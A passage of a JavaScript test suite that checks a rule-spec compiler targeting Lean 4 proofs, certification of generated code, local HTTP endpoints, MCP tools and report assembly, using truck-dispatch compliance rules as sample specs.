    assert.ok(cliHelp.stdout.includes('/project') && cliHelp.stdout.includes('/missing') && cliHelp.stdout.includes('/urgent') && cliHelp.stdout.includes('/resolve-clash'));
    return 'completeness detector, ingestDocuments reason fix & CLI verified';
  });

  await s.runCheck('resolve_contradiction retires CONTRADICTS edges, resolves proposals, and clears CONTESTED state', () => {
    const state = Engine.createInitialConsoleState();
    const p = Engine.create_project(state, { id: 'proj-rc', title: 'Clash Retirement Test', reason: 'Verify clash cleanup' });
    const rA = Engine.create_fractal_room(state, {
      title: 'Policy A',
      parent_room_id: p.active_room_id,
      derived_from_id: p.active_room_id,
      reason: 'Rule A.',
      enter: false
    }).room;
    const rB = Engine.create_fractal_room(state, {
      title: 'Policy B',
      parent_room_id: p.active_room_id,
      derived_from_id: p.active_room_id,
      reason: 'Rule B.',
      enter: false
    }).room;
    const edgeOut = Engine.add_web_edge(state, {
      source_id: rA.id,
      target_id: rB.id,
      type: 'CONTRADICTS',
      reason: 'A conflicts with B.'
    });
    assert.strictEqual(edgeOut.ok, true);
    assert.strictEqual(state.rooms[rA.id].state, 'CONTESTED');

    const bad = Engine.resolve_contradiction(state, { room_id: rA.id, reason: '' });
    assert.strictEqual(bad.ok, false);
    assert.strictEqual(bad.code, Engine.ERROR_CODES.ERR_REASON_REQUIRED);

    const resolved = Engine.resolve_contradiction(state, {
      room_id: rA.id,
      reason: 'Unified A and B via single config.'
    });
    assert.strictEqual(resolved.ok, true);
    assert.strictEqual(resolved.retired_edge_ids.length, 1);
    assert.strictEqual(resolved.resolved_proposal_ids.length, 1);
    assert.strictEqual(state.rooms[rA.id].state, 'BELIEVED');
    const pull = Engine.computeCompletionPull(state, { project_id: 'proj-rc' });
    const itemA = pull.ranked.find(x => x.room_id === rA.id);
    assert.ok(itemA && itemA.score < 10, `Expected cleared clash score < 10, got ${itemA && itemA.score}`);
    return 'resolve_contradiction lifecycle verified';
  });

  return s.finish();
}

async function runSteCompilerAndCertificationSuite(errorCodesCollector, warningsCollector) {
  const s = makeSuiteRunner(errorCodesCollector, warningsCollector);
  const ServerMod = require(path.join(PROJECT_DIR, 'server.js'));

  const complianceSte = [
    '# Auto Pitcher Dispatch Compliance Gate',
    'ENUM DriverStatus : PENDING, AVAILABLE, LOCKED',
    'INPUT clearinghouse_clear : Bool',
    'INPUT cdl_unexpired : Bool',
    'INPUT hos_hours : Nat',
    'INPUT admin_override : Bool',
    'OUTPUT allow_dispatch : Bool DEFAULT false',
    'OUTPUT status : DriverStatus DEFAULT PENDING',
    'FORBID allow_dispatch WHEN admin_override IS true',
    'WHEN admin_override IS true THEN status MUST BE LOCKED',
    'WHEN admin_override IS false AND clearinghouse_clear IS true AND cdl_unexpired IS true AND hos_hours >= 11 THEN allow_dispatch MUST BE true',
    'WHEN admin_override IS false AND clearinghouse_clear IS true AND cdl_unexpired IS true AND hos_hours >= 11 THEN status MUST BE AVAILABLE',
    'NEVER admin_override IS true AND allow_dispatch IS true',
    'REQUIRE hos_hours >= 11 FOR allow_dispatch IS true',
    'REQUIRE clearinghouse_clear IS true FOR status IS AVAILABLE',
    'INVARIANT override_locks_status : admin_override IS true IMPLIES status IS LOCKED'
  ].join('\n');

  await s.runCheck('STE parses valid spec (ENUM/INPUT/OUTPUT/WHEN/FORBID/NEVER/REQUIRE/INVARIANT)', () => {
    const parsed = Engine.parseSteSpec(complianceSte);
    assert.strictEqual(parsed.ok, true, parsed.error);
    assert.strictEqual(parsed.ast.inputs.length, 4);
    assert.strictEqual(parsed.ast.outputs.length, 2);
    assert.strictEqual(parsed.ast.rules.length, 4);
    assert.strictEqual(parsed.ast.invariants.length, 4);
    assert.ok(parsed.ast.spec_hash && parsed.ast.spec_hash.length === 16);
    return `hash=${parsed.ast.spec_hash}`;
  });

  await s.runCheck('STE Tier-0 catches intra-room rule contradiction instantly (<50ms)', () => {
    const conflicting = [
      'INPUT a : Bool',
      'OUTPUT out : Bool DEFAULT false',
      'WHEN a IS true THEN out MUST BE true',
      'WHEN a IS true THEN out MUST BE false'
    ].join('\n');
    const t0 = Date.now();
    const res = Engine.compileSteToLean(conflicting, { room_id: 'conflict-room' });
    const dt = Date.now() - t0;
    assert.strictEqual(res.ok, false);
    assert.strictEqual(res.code, Engine.ERROR_CODES.ERR_STE_CONTRADICTION);
    assert.ok(res.conflicts && res.conflicts.length >= 1);
    assert.strictEqual(res.conflicts[0].counterexample.a, true);
    assert.ok(dt < 50, `Expected <50ms, took ${dt}ms`);
    return `caught in ${dt}ms`;
  });

  await s.runCheck('STE Tier-0 catches invariant violation with counterexample (<50ms)', () => {
    const badInv = [
      'INPUT hos_hours : Nat',
      'OUTPUT allow_dispatch : Bool DEFAULT false',
      'WHEN hos_hours >= 8 THEN allow_dispatch MUST BE true',
      'REQUIRE hos_hours >= 11 FOR allow_dispatch IS true'
    ].join('\n');
    const t0 = Date.now();
    const res = Engine.compileSteToLean(badInv, { room_id: 'bad-inv' });
    const dt = Date.now() - t0;
    assert.strictEqual(res.ok, false);
    assert.strictEqual(res.code, Engine.ERROR_CODES.ERR_STE_INVARIANT_VIOLATION);
    assert.ok(res.invariant_failures && res.invariant_failures.length === 1);
    assert.ok(dt < 50, `Expected <50ms, took ${dt}ms`);
    return `caught at hos_hours=${res.invariant_failures[0].counterexample.hos_hours} in ${dt}ms`;
  });

  await s.runCheck('STE compiles to zero-sorry Lean 4.37.0 kernel proof + cache hit', async () => {
    const compiled = Engine.compileSteToLean(complianceSte, { room_id: 'ap-dispatch-gate' });
    assert.strictEqual(compiled.ok, true, compiled.error);
    assert.ok(!/\bsorry\b|\badmit\b/.test(compiled.lean_code), 'Compiled Lean must have zero sorry/admit');
    const pre = Engine.precheckLeanContract(compiled.lean_code);
    assert.strictEqual(pre.ok, true, pre.error);

    const localLean = findLocalLeanBinary();
    if (!localLean.found) {
      warningsCollector.push({ name: 'ste_lean4_compile', code: 'WARN_NO_LOCAL_LEAN', message: 'Local Lean 4 binary not found' });
      return 'skipped (no local lean)';
    }
    const v1 = await ServerMod.runRealLean4Verify(compiled.lean_code, { bypassCache: true });
    assert.strictEqual(v1.ok, true, `Lean 4 rejected compiled STE: ${v1.error}\n${compiled.lean_code}`);
    assert.strictEqual(v1.backend, 'lean4');
    assert.strictEqual(v1.exit_code, 0);

    const v2 = await ServerMod.runRealLean4Verify(compiled.lean_code);
    assert.strictEqual(v2.ok, true);
    assert.strictEqual(v2.cached, true, 'Expected second call to hit SHA-256 proof cache');
    return `lean4 ok in ${v1.duration_ms}ms, cache hit in ${v2.duration_ms}ms (${compiled.theorem_names.length} theorems)`;
  });

  await s.runCheck('Verified-by-construction JS emission + hand-written bug rejection + 100% certificate', async () => {
    const compiled = Engine.compileSteToLean(complianceSte, { room_id: 'cert-gate' });
    assert.strictEqual(compiled.ok, true, compiled.error);
    const localLean = findLocalLeanBinary();
    const lv = localLean.found ? await ServerMod.runRealLean4Verify(compiled.lean_code) : null;
    if (localLean.found) assert.strictEqual(lv.ok, true, lv.error);

    const emitted = Engine.compileSteToJs(compiled.ast, { room_id: 'cert-gate', fn_name: 'evalDispatchGate' });
    assert.strictEqual(emitted.ok, true);
    const room = {
      id: 'cert-gate',
      title: 'Dispatch Gate',
      ste_spec: compiled.canonical_ste,
      logic_contract: {},
      lean_verification: lv ? {
        status: 'VERIFIED', backend: 'lean4', engine: lv.engine,
        lean_version: lv.lean_version, exit_code: 0, spec_hash: compiled.spec_hash
      } : null,
      output_artifact: {
        filename: emitted.filename, language: 'javascript', code: emitted.code,
        generated_from_ste_hash: emitted.spec_hash
      }
    };
    const cert = Engine.certifyRoomFormalAccuracy(room, { runSandboxFn: ServerMod.runZeroEgressSandbox });
    assert.strictEqual(cert.ok, true, cert.verdict);
    assert.strictEqual(cert.impl_status, 'VERIFIED_BY_CONSTRUCTION');
    if (localLean.found) assert.strictEqual(cert.accuracy_100_certified, true, cert.verdict);

    // Buggy hand-written JS MUST be rejected by formal STE oracle
    const buggyJs = 'function evalDispatchGate(s) { return { allow_dispatch: true, status: "AVAILABLE" }; }';
    const badCert = Engine.certifyRoomFormalAccuracy(room, { code: buggyJs, fn_name: 'evalDispatchGate', runSandboxFn: ServerMod.runZeroEgressSandbox });
    assert.strictEqual(badCert.ok, false);
    assert.strictEqual(badCert.impl_status, 'FAILED');
    assert.strictEqual(badCert.accuracy_100_certified, false);

    // Correct hand-written JS passes exhaustive/partition check
    const goodJs = emitted.code;
    const goodHandCert = Engine.certifyRoomFormalAccuracy(room, { code: goodJs, fn_name: 'evalDispatchGate', runSandboxFn: ServerMod.runZeroEgressSandbox });
    assert.strictEqual(goodHandCert.ok, true);
    assert.strictEqual(goodHandCert.impl_status, 'EXHAUSTIVELY_VERIFIED');
    return `by_construction=${cert.impl_status}, buggy_rejected=${badCert.impl_status}, hand_ok=${goodHandCert.impl_status}`;
  });

  await s.runCheck('Cross-room STE conflict detection & batched project Lean 4 verification', async () => {
    const state = Engine.createInitialConsoleState();
    const p = Engine.create_project(state, { id: 'proj-ste-test', title: 'STE Test', reason: 'Test STE cross-room checks.' });
    assert.strictEqual(p.ok, true);
    const rA = Engine.create_fractal_room(state, {
      title: 'Policy Room A', parent_room_id: p.active_room_id, derived_from_id: p.active_room_id,
      reason: 'Room A rules.', enter: false
    }).room;
    const rB = Engine.create_fractal_room(state, {
      title: 'Policy Room B', parent_room_id: p.active_room_id, derived_from_id: p.active_room_id,
      reason: 'Room B rules.', enter: false
    }).room;
    state.rooms[rA.id].ste_spec = 'INPUT hold : Bool\nOUTPUT dispatch : Bool DEFAULT false\nWHEN hold IS true THEN dispatch MUST BE false';
    state.rooms[rB.id].ste_spec = 'INPUT hold : Bool\nOUTPUT dispatch : Bool DEFAULT false\nWHEN hold IS true THEN dispatch MUST BE true';

    const badCross = Engine.checkCrossRoomSteConsistency(state, 'proj-ste-test');
    assert.strictEqual(badCross.ok, false);
    assert.strictEqual(badCross.code, Engine.ERROR_CODES.ERR_STE_CONTRADICTION);
    assert.strictEqual(badCross.conflicts.length, 1);

    // Fix conflict and verify single-pass batched Lean 4 compilation
    state.rooms[rB.id].ste_spec = 'INPUT hold : Bool\nINPUT cleared : Bool\nOUTPUT allow_notify : Bool DEFAULT false\nWHEN hold IS false AND cleared IS true THEN allow_notify MUST BE true\nREQUIRE cleared IS true FOR allow_notify IS true';
    const goodCross = Engine.checkCrossRoomSteConsistency(state, 'proj-ste-test');
    assert.strictEqual(goodCross.ok, true);

    const bundle = Engine.compileProjectSteBundleToLean(state, 'proj-ste-test');
    assert.strictEqual(bundle.ok, true);
    assert.strictEqual(bundle.compiled_rooms.length, 2);

    const localLean = findLocalLeanBinary();
    if (localLean.found) {
      const batchLv = await ServerMod.runRealLean4Verify(bundle.lean_code);
      assert.strictEqual(batchLv.ok, true, `Batched Lean 4 failed: ${batchLv.error}`);
    }
    return `conflict_caught=1, batch_rooms=${bundle.compiled_rooms.length}`;
  });

  await s.runCheck('split_room runs instant Tier-0 STE consistency check at split time', () => {
    const state = Engine.createInitialConsoleState();
    const p = Engine.create_project(state, { id: 'proj-ste-split', title: 'Split Test', reason: 'Test split-time STE check.' });
    const parent = Engine.create_fractal_room(state, {
      title: 'Oversized Policy', parent_room_id: p.active_room_id, derived_from_id: p.active_room_id,
      body: 'Line 1\nLine 2\nLine 3', reason: 'Needs split.', enter: true
    }).room;
    const sp = Engine.split_room(state, parent.id, [
      { title: 'Part A', body: 'A', ste_spec: 'INPUT flag : Bool\nOUTPUT go : Bool DEFAULT false\nWHEN flag IS true THEN go MUST BE true' },
      { title: 'Part B', body: 'B', ste_spec: 'INPUT flag : Bool\nOUTPUT go : Bool DEFAULT false\nWHEN flag IS true THEN go MUST BE false' }
    ]);
    assert.strictEqual(sp.ok, true);
    assert.ok(sp.ste_split_check, 'Expected ste_split_check on split_room result');
    assert.strictEqual(sp.ste_split_check.ok, false);
    assert.strictEqual(sp.ste_split_check.cross_room_conflicts.length, 1);
    return 'split_room caught cross-child STE conflict';
  });

  await s.runCheck('HTTP /api/ste/compile-verify & /api/ste/certify-project + MCP tools', async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-ste-http-'));
    const port = await getFreePort();
    const srvProc = spawn(process.execPath, [path.join(PROJECT_DIR, 'server.js')], {
      env: Object.assign({}, process.env, {
        PORT: String(port),
        PENNY_DATA_DIR: tmpDir,
        PENNY_DISABLE_CLOUD_WORKER: '1',
        PENNY_TEST_MODE: '1'
      }),
      stdio: ['ignore', 'pipe', 'pipe'],
      windowsHide: true
    });
    const baseUrl = `http://127.0.0.1:${port}`;
    try {
      await waitForServerReady(baseUrl, 5000);
      const tokenPath = path.join(tmpDir, 'exocortex_local_token.txt');
      const localTok = fs.existsSync(tokenPath) ? fs.readFileSync(tokenPath, 'utf8').trim() : '';
      const authReq = (p, bodyObj) => new Promise((resolve, reject) => {
        const bodyStr = JSON.stringify(bodyObj);
        const u = new URL(`${baseUrl}${p}`);
        const req = http.request(u, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Content-Length': Buffer.byteLength(bodyStr),
            'Authorization': `LocalToken ${localTok}`
          },
          timeout: 25000
        }, (resp) => {
          let raw = '';
          resp.on('data', c => { raw += c.toString(); });
          resp.on('end', () => {
            try { resolve({ status: resp.statusCode, json: JSON.parse(raw || '{}') }); }
            catch (e) { reject(e); }
          });
        });
        req.on('error', reject);
        req.write(bodyStr);
        req.end();
      });

      const compRes = await authReq('/api/ste/compile-verify', {
        room_id: 'room-general',
        ste_spec: complianceSte,
        emit_verified_js: true,
        fn_name: 'evalDispatchGate',
        save_to_room: true
      });
      assert.strictEqual(compRes.status, 200);
      assert.strictEqual(compRes.json.ok, true, compRes.json.error);
      assert.strictEqual(compRes.json.formal_certificate.accuracy_100_certified, true);
      assert.ok(compRes.json.human_translation && compRes.json.human_translation.ok && compRes.json.human_translation.lines.length >= 6);

      // GET /api/ste/rulebook returns shared AI + human rulebook
      const rbRes = await httpRequestJson(`${baseUrl}/api/ste/rulebook`, 'GET', null, 5000);
      assert.strictEqual(rbRes.status, 200);
      assert.strictEqual(rbRes.json.ok, true);
      assert.strictEqual(rbRes.json.rulebook.room_id, 'room-method-ste-rulebook');

      // Failed /api/ste/compile-verify persists actionable feedback onto room & surfaces in Active Zone
      const badSteRes = await authReq('/api/ste/compile-verify', {
        room_id: 'room-general',
        ste_spec: 'this is just informal english prose',
        save_to_room: true
      });
      assert.strictEqual(badSteRes.status, 200);
      assert.strictEqual(badSteRes.json.ok, false);
      assert.ok(badSteRes.json.feedback && badSteRes.json.feedback.category === 'SYNTAX_ERROR');
      assert.ok(badSteRes.json.feedback.ai_fix_hints && badSteRes.json.feedback.ai_fix_hints.length >= 1);
      const savedAfterBad = JSON.parse(fs.readFileSync(path.join(tmpDir, 'exocortex_console.json'), 'utf8'));
      assert.strictEqual(savedAfterBad.rooms['room-general'].last_lean_attempt.ok, false);
      assert.strictEqual(savedAfterBad.rooms['room-general'].last_lean_attempt.feedback.category, 'SYNTAX_ERROR');
      const promptPayload = Engine.assembleZonePromptPayload(savedAfterBad, { userMessage: 'fix my proof' });
      assert.ok(promptPayload.prompt.includes('SYNTAX_ERROR'), 'Expected Active Zone prompt to show failure category');
      assert.ok(promptPayload.prompt.includes('room-method-ste-rulebook'), 'Expected Active Zone prompt to cite rulebook room');

      const certRes = await authReq('/api/ste/certify-project', {
        project_id: 'all',
        verify_lean: true
      });
      assert.strictEqual(certRes.status, 200);
      assert.strictEqual(certRes.json.ok, true);
      assert.strictEqual(certRes.json.accuracy_100_certified, true);

      // Verify MCP tools against same isolated state file
      const mcpStateFile = path.join(tmpDir, 'exocortex_console.json');
      const mcpOut = spawnSync(process.execPath, [path.join(PROJECT_DIR, 'penny-mcp', 'server.js')], {
        input: [
          JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/list' }),
          JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'penny_certify_project', arguments: { project_id: 'all', verify_lean: false } } }),
          JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'penny_get_ste_rulebook', arguments: {} } }),
          JSON.stringify({ jsonrpc: '2.0', id: 4, method: 'tools/call', params: { name: 'penny_compile_ste', arguments: { room_id: 'room-general', ste_spec: 'INPUT x : Bool\nOUTPUT y : Bool\nWHEN x IS true THEN y MUST BE true\nWHEN x IS true THEN y MUST BE false', save_to_room: false } } })
        ].join('\n') + '\n',
        env: Object.assign({}, process.env, { PENNY_STATE_FILE: mcpStateFile }),
        encoding: 'utf8',
        timeout: 15000,
        windowsHide: true
      });
      const mcpLines = String(mcpOut.stdout || '').trim().split(/\r?\n/).filter(Boolean).map(l => JSON.parse(l));
      const toolsMsg = mcpLines.find(m => m.id === 1);
      const toolNames = (toolsMsg && toolsMsg.result && toolsMsg.result.tools || []).map(t => t.name);
      assert.ok(toolNames.includes('penny_compile_ste'), 'Missing penny_compile_ste MCP tool');
      assert.ok(toolNames.includes('penny_certify_project'), 'Missing penny_certify_project MCP tool');
      assert.ok(toolNames.includes('penny_get_ste_rulebook'), 'Missing penny_get_ste_rulebook MCP tool');
      const certMsg = mcpLines.find(m => m.id === 2);
      assert.strictEqual(certMsg && certMsg.result && certMsg.result.isError, false, JSON.stringify(certMsg));
      const rbMsg = mcpLines.find(m => m.id === 3);
      assert.strictEqual(rbMsg && rbMsg.result && rbMsg.result.isError, false);
      const rbText = rbMsg.result.content[0].text;
      assert.ok(rbText.length < 3000, `Expected compact rulebook < 3000 chars, got ${rbText.length}`);
      const rbPayload = JSON.parse(rbText);
      assert.strictEqual(rbPayload.rulebook.room_id, 'room-method-ste-rulebook');
      const failSteMsg = mcpLines.find(m => m.id === 4);
      assert.strictEqual(failSteMsg && failSteMsg.result && failSteMsg.result.isError, true);
      const failStePayload = JSON.parse(failSteMsg.result.content[0].text);
      assert.strictEqual(failStePayload.feedback.category, 'CONTRADICTION');

      // Direct verification of Lean 4-backed penny_check_entailment tool
      const mcpMod = require(path.join(PROJECT_DIR, 'penny-mcp', 'server.js'));
      const mt = await mcpMod.dispatchRpcRequest({
        jsonrpc: '2.0', id: 10, method: 'tools/call',
        params: { name: 'penny_check_entailment', arguments: { premises: ['p -> q', '!q'], conclusion: '!p' } }
      });
      const mtBody = JSON.parse(mt.response.result.content[0].text);
      assert.strictEqual(mtBody.ok, true);
      assert.strictEqual(mtBody.entailed, true);
      assert.strictEqual(mtBody.answer, 'YES');
      assert.strictEqual(mtBody.lean_verified, true);
      const ac = await mcpMod.dispatchRpcRequest({
        jsonrpc: '2.0', id: 11, method: 'tools/call',
        params: { name: 'penny_check_entailment', arguments: { premises: ['p -> q', 'q'], conclusion: 'p' } }
      });
      const acBody = JSON.parse(ac.response.result.content[0].text);
      assert.strictEqual(acBody.ok, true);
      assert.strictEqual(acBody.entailed, false);
      assert.strictEqual(acBody.answer, 'NO');
      assert.deepStrictEqual(acBody.counterexample, { p: false, q: true });
      assert.strictEqual(acBody.lean_verified, true);

      // Direct verification of static penny_check_python_contract tool
      const badPy = await mcpMod.dispatchRpcRequest({
        jsonrpc: '2.0', id: 12, method: 'tools/call',
        params: { name: 'penny_check_python_contract', arguments: { code: 'def wrong_fn(x):\n    return re.findall(r"\\d+", x\n', entry_point: 'task_func' } }
      });
      const badPyBody = JSON.parse(badPy.response.result.content[0].text);
      assert.strictEqual(badPyBody.ok, false);
      assert.ok(badPyBody.issues.some(x => x.includes('Missing import')));
      assert.ok(badPyBody.issues.some(x => x.includes('entry point')));
      assert.ok(badPyBody.issues.some(x => x.includes('Unclosed')));
      const goodPy = await mcpMod.dispatchRpcRequest({
        jsonrpc: '2.0', id: 13, method: 'tools/call',
        params: { name: 'penny_check_python_contract', arguments: { code: 'import re\ndef task_func(x):\n    return re.findall(r"\\d+", x)\n', entry_point: 'task_func' } }
      });
      const goodPyBody = JSON.parse(goodPy.response.result.content[0].text);
      assert.strictEqual(goodPyBody.ok, true);
      assert.strictEqual(goodPyBody.issue_count, 0);
      return 'HTTP STE routes + compact rulebook + Lean entailment + Python contract + failure feedback + MCP tools verified';
    } finally {
      try { srvProc.kill(); } catch (_) {}
      try { fs.rmSync(tmpDir, { recursive: true, force: true }); } catch (_) {}
    }
  });

  await s.runCheck('Rulebook room, plain-English human translation & failure feedback taxonomy', () => {
    const state = Engine.createInitialConsoleState();
    const rbRoom = state.rooms['room-method-ste-rulebook'];
    assert.ok(rbRoom, 'Expected built-in room-method-ste-rulebook');
    assert.strictEqual(rbRoom.kind, 'method');
    assert.strictEqual(rbRoom.state, 'DORMANT');
    assert.strictEqual(rbRoom.project_id, 'system');

    // Must not inflate provenance orphans or project completion blockers
    const audit = Engine.audit_reason_provenance(state);
    assert.strictEqual(audit.orphaned_rooms.some(o => o.room_id === 'room-method-ste-rulebook'), false);
    assert.strictEqual(audit.orphaned_rules.some(o => o.room_id === 'room-method-ste-rulebook'), false);
    const pull = Engine.computeCompletionPull(state, { project_id: 'all' });
    assert.strictEqual(pull.ranked.some(r => r.room_id === 'room-method-ste-rulebook'), false);

    // Rosetta Stone & human translation
    const rb = Engine.getSteLanguageRulebook();
    assert.ok(rb.rosetta_stone.length >= 9);
    const human = Engine.explainSteInPlainEnglish(complianceSte);
    assert.strictEqual(human.ok, true);
    assert.ok(human.summary_text.includes('Block "allow dispatch"'));
    assert.ok(human.summary_text.includes('Safety rule: "allow dispatch" can only be true if "hos hours" is at least 11'));

    // Feedback taxonomy covers syntax, informal prose/sorry/stub, type, contradiction, invariant, kernel
    const fSorry = Engine.buildFormalProofFeedback({ code: Engine.ERROR_CODES.ERR_LEAN_SORRY_DETECTED, error: 'sorry detected' });
    assert.strictEqual(fSorry.category, 'INFORMAL_PROOF_OR_STUB');
    const fStub = Engine.buildFormalProofFeedback({ code: Engine.ERROR_CODES.ERR_LEAN_STUB_SPEC, error: 'Prop := True' });
    assert.strictEqual(fStub.category, 'INFORMAL_PROOF_OR_STUB');
    const fProse = Engine.buildFormalProofFeedback({ code: Engine.ERROR_CODES.ERR_LEAN_MISSING_DECL, error: 'missing decl' });
    assert.strictEqual(fProse.category, 'INFORMAL_PROOF_OR_STUB');
    const fSyn = Engine.buildFormalProofFeedback({ code: Engine.ERROR_CODES.ERR_STE_PARSE_FAIL, error: 'Line 2: Unrecognized' }, { source_text: 'INPUT a : Bool\nbad line' });
    assert.strictEqual(fSyn.category, 'SYNTAX_ERROR');
    assert.strictEqual(fSyn.line_errors[0].line, 2);
    assert.strictEqual(fSyn.line_errors[0].snippet, 'bad line');
    const fType = Engine.buildFormalProofFeedback({ code: Engine.ERROR_CODES.ERR_STE_TYPE_ERROR, error: 'Line 1: Unknown field' });
    assert.strictEqual(fType.category, 'TYPE_ERROR');
    const fKern = Engine.buildFormalProofFeedback({ code: Engine.ERROR_CODES.ERR_LEAN_COMPILE_FAIL, error: 'x.lean:3:2: error: unsolved goals' });
    assert.strictEqual(fKern.category, 'LEAN_KERNEL_ERROR');
    assert.strictEqual(fKern.line_errors[0].line, 3);
    assert.ok(fKern.ai_fix_hints.some(h => h.includes('room-method-ste-rulebook')));

    // Visibility gradient promotes rulebook to DIM on proof failure, stays quiet otherwise
    const gQuiet = Engine.computeVisibilityGradient(state, { userMessage: 'what is for dinner' });
    assert.strictEqual(gQuiet.rooms['room-method-ste-rulebook'].tier, 'RUNE');
    state.rooms['room-general'].last_lean_attempt = { ok: false, code: Engine.ERROR_CODES.ERR_STE_PARSE_FAIL, error: 'bad syntax' };
    const gFail = Engine.computeVisibilityGradient(state, { userMessage: 'help me' });
    assert.strictEqual(gFail.rooms['room-method-ste-rulebook'].tier, 'DIM');

    return 'rulebook, human translation, visibility & 6 feedback categories verified';
  });

  await s.runCheck('Long room_id theorem names stay unique and compile in Lean 4', () => {
    const longSpec = [
      'INPUT a : Bool',
      'INPUT b : Bool',
      'INPUT c : Bool',
      'OUTPUT ok_out : Bool DEFAULT false',
      'FORBID ok_out WHEN a IS false OR b IS false',
      'WHEN a IS true AND b IS true AND c IS true THEN ok_out MUST BE true',
      'REQUIRE a IS true FOR ok_out IS true',
      'REQUIRE b IS true FOR ok_out IS true',
      'REQUIRE c IS true FOR ok_out IS true'
    ].join('\n');
    const comp = Engine.compileSteToLean(longSpec, { room_id: 'room-very-long-exocortex-architecture-id' });
    assert.strictEqual(comp.ok, true, comp.error);
    assert.strictEqual(new Set(comp.theorem_names).size, comp.theorem_names.length, `Duplicate theorem names: ${comp.theorem_names.join(', ')}`);
    return `${comp.theorem_names.length} unique theorems`;
  });

  await s.runCheck('Human-first STE labels (AS "..." / LABEL) compile in Lean 4 and render natural English', async () => {
    const labeledSte = [
      'ENUM Status : PENDING, READY, HELD AS "Driver dispatch status"',
      'LABEL READY AS "Cleared for loads"',
      'LABEL HELD AS "Paused by admin"',
      'INPUT admin_chat : Bool AS "Admin took over the driver chat"',
      'INPUT hrs_left : Nat AS "Remaining driving hours"',
      'OUTPUT allow_load : Bool DEFAULT false AS "Allow dispatching this driver"',
      'OUTPUT drv_status : Status DEFAULT PENDING AS "Driver status"',
      'FORBID allow_load WHEN admin_chat IS true',
      'WHEN admin_chat IS true THEN drv_status MUST BE HELD',
      'WHEN admin_chat IS false AND hrs_left >= 11 THEN allow_load MUST BE true',
      'WHEN admin_chat IS false AND hrs_left >= 11 THEN drv_status MUST BE READY',
      'NEVER admin_chat IS true AND allow_load IS true',
      'REQUIRE hrs_left >= 11 FOR allow_load IS true'
    ].join('\n');
    const comp = Engine.compileSteToLean(labeledSte, { room_id: 'labeled-driver-gate' });
    assert.strictEqual(comp.ok, true, comp.error);
    const localLean = findLocalLeanBinary();
    if (localLean.found) {
      const lv = await ServerMod.runRealLean4Verify(comp.lean_code);
      assert.strictEqual(lv.ok, true, `Lean rejected labeled STE: ${lv.error}`);
    }
    const human = Engine.explainSteInPlainEnglish(labeledSte);
    assert.strictEqual(human.ok, true, human.error);
    assert.ok(human.summary_text.includes('Admin took over the driver chat'), `Expected human input label in:\n${human.summary_text}`);
    assert.ok(human.summary_text.includes('Allow dispatching this driver'), `Expected human output label in:\n${human.summary_text}`);
    assert.ok(human.summary_text.includes('Paused by admin'), `Expected enum variant label in:\n${human.summary_text}`);
    assert.ok(human.summary_text.includes('Remaining driving hours'), `Expected numeric input label in:\n${human.summary_text}`);
    return 'human-first labels compiled & humanized';
  });

  await s.runCheck('Universal generate_program step cursor, multi-anchor & Markdown report blueprint', async () => {
    const state = Engine.createInitialConsoleState();
    const p = Engine.create_project(state, { id: 'proj-gen-report', title: 'Safety Analysis Report', reason: 'Test report generation.' });
    assert.strictEqual(p.ok, true);
    const bp = Engine.set_project_output_blueprint(state, 'proj-gen-report', {
      output_type: 'report',
      title: 'Weekly Dispatch Safety Report',
      files: [{ filename: 'safety_report.md', sections: ['executive_summary', 'analysis', 'conclusion'] }]
    });
    assert.strictEqual(bp.ok, true);

    const rExec = Engine.create_fractal_room(state, { title: 'Executive Summary', parent_room_id: p.active_room_id, derived_from_id: p.active_room_id, reason: 'Summary.', enter: false }).room;
    const rAn = Engine.create_fractal_room(state, { title: 'Driver Trends', parent_room_id: p.active_room_id, derived_from_id: p.active_room_id, reason: 'Analysis.', enter: false }).room;
    const rCon = Engine.create_fractal_room(state, { title: 'Next Actions', parent_room_id: p.active_room_id, derived_from_id: p.active_room_id, reason: 'Conclusion.', enter: false }).room;

    Engine.set_room_output(state, rCon.id, { filename: 'safety_report.md', language: 'markdown', section: 'conclusion', code: 'Keep the 11-hour HOS gate active.' });
    Engine.set_room_output(state, rExec.id, { filename: 'safety_report.md', language: 'markdown', section: 'executive_summary', anchors: ['top', 'bottom'], code: 'All safety gates held this week.' });
    Engine.set_room_output(state, rAn.id, { filename: 'safety_report.md', language: 'markdown', section: 'analysis', code: 'Zero overrides were bypassed.' });

    // Step 0 -> Step 1 -> Step 2 -> Step 3 (closing mirror)
    const s0 = Engine.generate_program(state, { project_id: 'proj-gen-report', mode: 'step', step_index: 0, runSandboxFn: ServerMod.runZeroEgressSandbox });
    assert.strictEqual(s0.ok, true, s0.error);
    assert.strictEqual(s0.total_steps, 4);
    assert.strictEqual(s0.current_step.room_id, rExec.id);
    assert.strictEqual(s0.current_step.anchor, 'top');
    assert.strictEqual(s0.manifest[1].content, undefined, 'INV_2: manifest must not leak body content');
    assert.strictEqual(s0.next_step_index, 1);

    const s1 = Engine.generate_program(state, { project_id: 'proj-gen-report', mode: 'step', step_index: 1 });
    assert.strictEqual(s1.current_step.room_id, rAn.id);

    const s3 = Engine.generate_program(state, { project_id: 'proj-gen-report', mode: 'step', step_index: 3 });
    assert.strictEqual(s3.current_step.anchor, 'bottom');
    assert.strictEqual(s3.is_complete, true);

    const all = Engine.generate_program(state, { project_id: 'proj-gen-report', mode: 'assemble_all', runSandboxFn: ServerMod.runZeroEgressSandbox });
    assert.strictEqual(all.ok, true);
    assert.strictEqual(all.files.length, 1);
    const md = all.files[0].content;
    assert.ok(md.indexOf('All safety gates held') < md.indexOf('Zero overrides were bypassed'));
    assert.ok(md.indexOf('Zero overrides were bypassed') < md.indexOf('Keep the 11-hour HOS gate active'));
    assert.ok(md.includes('[MIRROR: Executive Summary]'));

    // HTTP + MCP check via isolated temp dir
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'penny-gen-http-'));
    const port = await getFreePort();
    const srvProc = spawn(process.execPath, [path.join(PROJECT_DIR, 'server.js')], {
      env: Object.assign({}, process.env, { PORT: String(port), PENNY_DATA_DIR: tmpDir, PENNY_DISABLE_CLOUD_WORKER: '1', PENNY_TEST_MODE: '1' }),
      stdio: ['ignore', 'pipe', 'pipe'], windowsHide: true
    });
    const baseUrl = `http://127.0.0.1:${port}`;
    try {
